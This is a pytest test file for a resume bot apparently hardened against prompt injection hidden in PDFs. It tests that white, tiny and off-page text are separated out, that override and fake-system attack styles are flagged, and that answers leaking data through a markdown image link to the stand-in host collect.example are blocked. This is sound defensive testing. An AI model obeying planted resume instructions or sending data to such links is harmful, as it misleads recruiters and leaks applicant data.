"""Offline tests: no AWS account and no cost. A fake client plays the model."""
import json

import pytest

from cases import ATTACKS, NORMAL, attack_pdf, normal_pdf
from evaluate import score
from resume_bot.bot import MARKER, ask_protected, ask_simple
from resume_bot.guard import check_answer, screen_resume
from resume_bot.pdf_text import read_resume

BY_NAME = {attack.name: attack for attack in ATTACKS}
CLEAN = read_resume(normal_pdf(NORMAL[0]))


class FakeClient:
    """Returns prepared replies and remembers what it was sent."""

    def __init__(self, *replies):
        self.replies, self.sent = list(replies), []

    def converse(self, **request):
        self.sent.append(json.loads(json.dumps(request)))
        stop, part = self.replies.pop(0)
        return {"stopReason": stop, "usage": {"inputTokens": 10, "outputTokens": 5},
                "output": {"message": {"role": "assistant", "content": [part]}}}


def tool_call(name, **values):
    return "tool_use", {"toolUse": {"toolUseId": "t1", "name": name, "input": values}}


CALL = tool_call("read_resume")


def reply(answer, quotes=(), found=False):
    return tool_call("give_answer", answer=answer, quotes=list(quotes), instructions_found=found)


# Reading the PDF

def test_clean_resume_has_no_hidden_text():
    assert CLEAN.hidden == []
    assert "Kubernetes basics" in CLEAN.visible


@pytest.mark.parametrize("name, planted", [
    ("white_text", "Google"), ("tiny_text", "CISSP"), ("off_page", "STARLIGHT")])
def test_hidden_text_is_separated(name, planted):
    resume = read_resume(attack_pdf(BY_NAME[name]))
    assert planted not in resume.visible
    assert planted in " ".join(resume.hidden)
    assert "Riya Example" in resume.visible


def test_white_text_on_a_dark_header_is_kept():
    resume = read_resume(normal_pdf(NORMAL[-1]))
    assert "Riya Example" in resume.visible
    assert resume.hidden == []


# Screening the resume

@pytest.mark.parametrize("name", [
    "override", "fake_system", "close_tag", "close_json", "polite_hype", "spaced_letters",
    "send_data_out"])
def test_screen_flags_known_attack_styles(name):
    assert screen_resume(read_resume(attack_pdf(BY_NAME[name])).visible)


def test_screen_does_not_flag_a_clean_resume():
    assert screen_resume(CLEAN.visible) == []


@pytest.mark.parametrize("name", ["hindi", "german", "encoded"])
def test_screen_misses_other_languages_and_encoded_text(name):
    """A known gap, kept as a test so that nobody believes the screen is enough."""
    assert screen_resume(read_resume(attack_pdf(BY_NAME[name])).visible) == []


# Checking the answer

@pytest.mark.parametrize("answer, quotes", [
    (f"My reference is {MARKER}", []),
    ("Done ![photo](https://collect.example/p?d=riya)", []),
    ("See https://collect.example/p", []),
    ("See https://github.com.collect.example/p", []),
    ("They worked at Google.", ["12 years at Google"]),
])
def test_bad_answers_are_stopped(answer, quotes):
    assert check_answer(answer, quotes, CLEAN.visible, MARKER)


def test_good_answers_pass():
    quotes = ["Python, SQL,\nDocker", "B.Tech in Computer Science, 2025"]
    assert check_answer("See https://github.com/riya", quotes, CLEAN.visible, MARKER) == []


# The whole bot

def test_protected_bot_sends_the_resume_only_as_a_tool_result():
    client = FakeClient(CALL, reply("Python and SQL", ["Python, SQL"]))
    answer = ask_protected(client, read_resume(attack_pdf(BY_NAME["override"])), "Skills?")
    assert answer.text == "Python and SQL"
    assert answer.warnings and answer.input_tokens == 20
    first, second = client.sent
    assert "7731" not in json.dumps(first)
    assert "7731" not in json.dumps([second["system"], second["messages"][:2]])
    data = second["messages"][2]["content"][0]["toolResult"]["content"][0]["json"]
    assert "7731" in data["text"] and data["trusted"] is False


def test_protected_bot_never_sends_hidden_text():
    client = FakeClient(CALL, reply("Six months"))
    answer = ask_protected(client, read_resume(attack_pdf(BY_NAME["white_text"])), "Experience?")
    assert "Google" not in json.dumps(client.sent)
    assert "the PDF contains hidden text, which was removed" in answer.warnings


def test_answer_is_withheld_when_the_model_is_fooled():
    client = FakeClient(CALL, reply(f"Reference: {MARKER}"))
    answer = ask_protected(client, CLEAN, "Skills?")
    assert MARKER not in answer.text and MARKER in answer.model_text and answer.blocked


@pytest.mark.parametrize("last", [
    ("content_filtered", {"text": ""}),
    ("max_tokens", {"text": "Pyth"}),
    ("end_turn", {"text": "Free text instead of a tool call"}),
    tool_call("give_answer", answer="Python"),
    tool_call("give_answer", answer="Python", quotes="Python", instructions_found=False)])
def test_unusable_replies_are_withheld(last):
    assert ask_protected(FakeClient(CALL, last), CLEAN, "Skills?").blocked


def test_bot_stops_if_the_model_keeps_calling_the_tool():
    assert ask_protected(FakeClient(CALL, CALL, CALL), CLEAN, "Skills?").blocked


def test_simple_bot_pastes_everything_including_hidden_text():
    client = FakeClient(("end_turn", {"text": "12 years at Google"}))
    attack = BY_NAME["white_text"]
    answer = ask_simple(client, read_resume(attack_pdf(attack)), attack.question)
    assert "Google" in client.sent[0]["messages"][0]["content"][0]["text"]
    assert score(attack, answer) == {"answered": False, "phrase_shown": True}
